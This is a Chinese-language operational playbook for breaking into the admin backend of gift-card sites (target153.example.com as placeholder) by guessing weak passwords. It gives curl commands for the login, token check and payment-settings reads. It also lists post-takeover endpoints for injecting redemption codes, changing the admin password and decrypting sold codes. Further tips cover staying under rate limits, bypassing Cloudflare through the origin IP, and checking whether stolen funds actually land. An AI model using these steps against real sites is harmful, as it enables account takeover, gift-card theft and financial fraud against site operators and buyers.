# 礼卡站 /admin 后台弱凭据 → Bearer token 接管管理面

## 一、前置条件 / 指纹
- 目标：礼卡/兑换卡站点，Next.js 前端 + Cloudflare 前置（解析到源站 IP，源站 :3000 通常同后端）。
- 登录页 URL 恒为 `/admin/login`；页面 HTML 引用 `/app/admin/login/page-<hash>.js`（Next.js App Router chunk）。
- 从该 chunk 里 grep 可确定登录契约：
 - 登录端点：`POST /api/admin/auth/login`，请求体 JSON `{"username":"...","password":"..."}`
 - 成功后：`localStorage.setItem('admin_token', token)`；后续请求头 `Authorization: Bearer <token>`
- 无关卡：无验证码、无失败锁定（实测连发 12 次失败仅回 401，未锁用户/未出 429）。

## 二、复现命令（curl，必须 --noproxy '*' 直连，带正常浏览器 UA）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
BASE='https://www.target153.example.com'

# 0) 确认登录契约（可选）
curl -s --noproxy '*' -A "$UA" "$BASE/admin/login" | grep -oE 'app/admin/login/page-[^"]+\.js'
# 取到 chunk 路径后：curl 该 chunk 并 grep -E 'auth/login|admin_token|Bearer'

# 1) 弱凭据尝试（命中即停；先打最可能的一组）
curl -s --noproxy '*' -A "$UA" -X POST "$BASE/api/admin/auth/login" \
 -H 'Content-Type: application/json' \
 -d '{"username":"admin","password":"admin8888"}'
# 命中回显：200 {"success":true,"message":"管理员登录成功","data":{"username":"admin","token":"YWRtaW46..."}}

# 2) 用 token 验证会话
TOKEN='<上一步 data.token>'
curl -s --noproxy '*' -A "$UA" "$BASE/api/admin/auth/check" -H "Authorization: Bearer $TOKEN"
# 200 {"success":true,"data":{"authenticated":true,"username":"admin"}}

# 3) 读管理面（配置/网关）
curl -s --noproxy '*' -A "$UA" "$BASE/api/admin/settings/payment" -H "Authorization: Bearer $TOKEN"
# 200 settings{gatewayMode:"strict_simulation",stripe.enabled:false,usdt.autoFulfill:false,risk{...LuhnCheck...}}
```

## 三、判据
- 登录成功唯一判据：HTTP 200 且 body `success=true` 且 `data.token` 非空。
- 会话有效：`/api/admin/auth/check` 回 `authenticated=true` 且 username 与登录一致。
- 管理面真实可写：带 token 的 `/api/admin/settings/*`、`/api/admin/stats` 等返回 200 真实数据（非 401）。
- 必带负控：同账号打 `admin/admin`、`admin/123456`、`admin/admin123`、`admin/<品牌词>` 等，均应 401 AUTH_FAILED，才能判定是弱口令而非"任意口令放行"。

## 四、拿到 token 后的可用写面（续接资金/库存链路）
- `POST /api/admin/keys`（本站在实测中为零鉴权）按 skuId 写任意码入库；
- `PUT /api/admin/auth/password`（改管理员口令，注意别把自己锁出去，先备份原口令）；
- 商品/面额/库存管理接口（改 SKU、stockCount）；
- `POST /api/vault/reveal` 凭 orderId 服务端解密返明文码（零鉴权时可直取已售码，但若无对应订单/库存全 SOLD 则取不到）。
- 库存现状陷阱：`/api/admin/stats` 可能谎报 `availableKeysCount`（如报 358），实际 401 条全 SOLD/LOCKED、SKU stockCount=0 → **有后台 token 但前台无法成单取码**，此时需靠 `POST /api/admin/keys` 自行灌码才能继续走发货，但不代表能真实到账资金。

## 五、失败常见原因
- 401 AUTH_FAILED：口令不在字典里，扩大候选口令（品牌词+888/8888/123456、站点名+年份）；保持 ≤15 组避免触发风控。
- Cloudflare 5xx/挑战页：换正常浏览器 UA、去掉可疑头、降低频率；必要时解析源站 IP 直连并带 Host 头。
- 200 但 token 为空 / success=false：账号不存在或字段名不同（先按前端 chunk 里的字段名核对，可能叫 account/pass）。
- check 接口 401：token 未带 `Bearer ` 前缀，或请求头被 CDN 过滤。
- 代付/提现打到"成功"却不等于到账：注意 `gatewayMode=strict_simulation` 表示网关为模拟模式，接口成功仅是状态流转，需以真实资金落地/链上到账为准（见同类负面情报：后台资金下发链为模拟实现）。
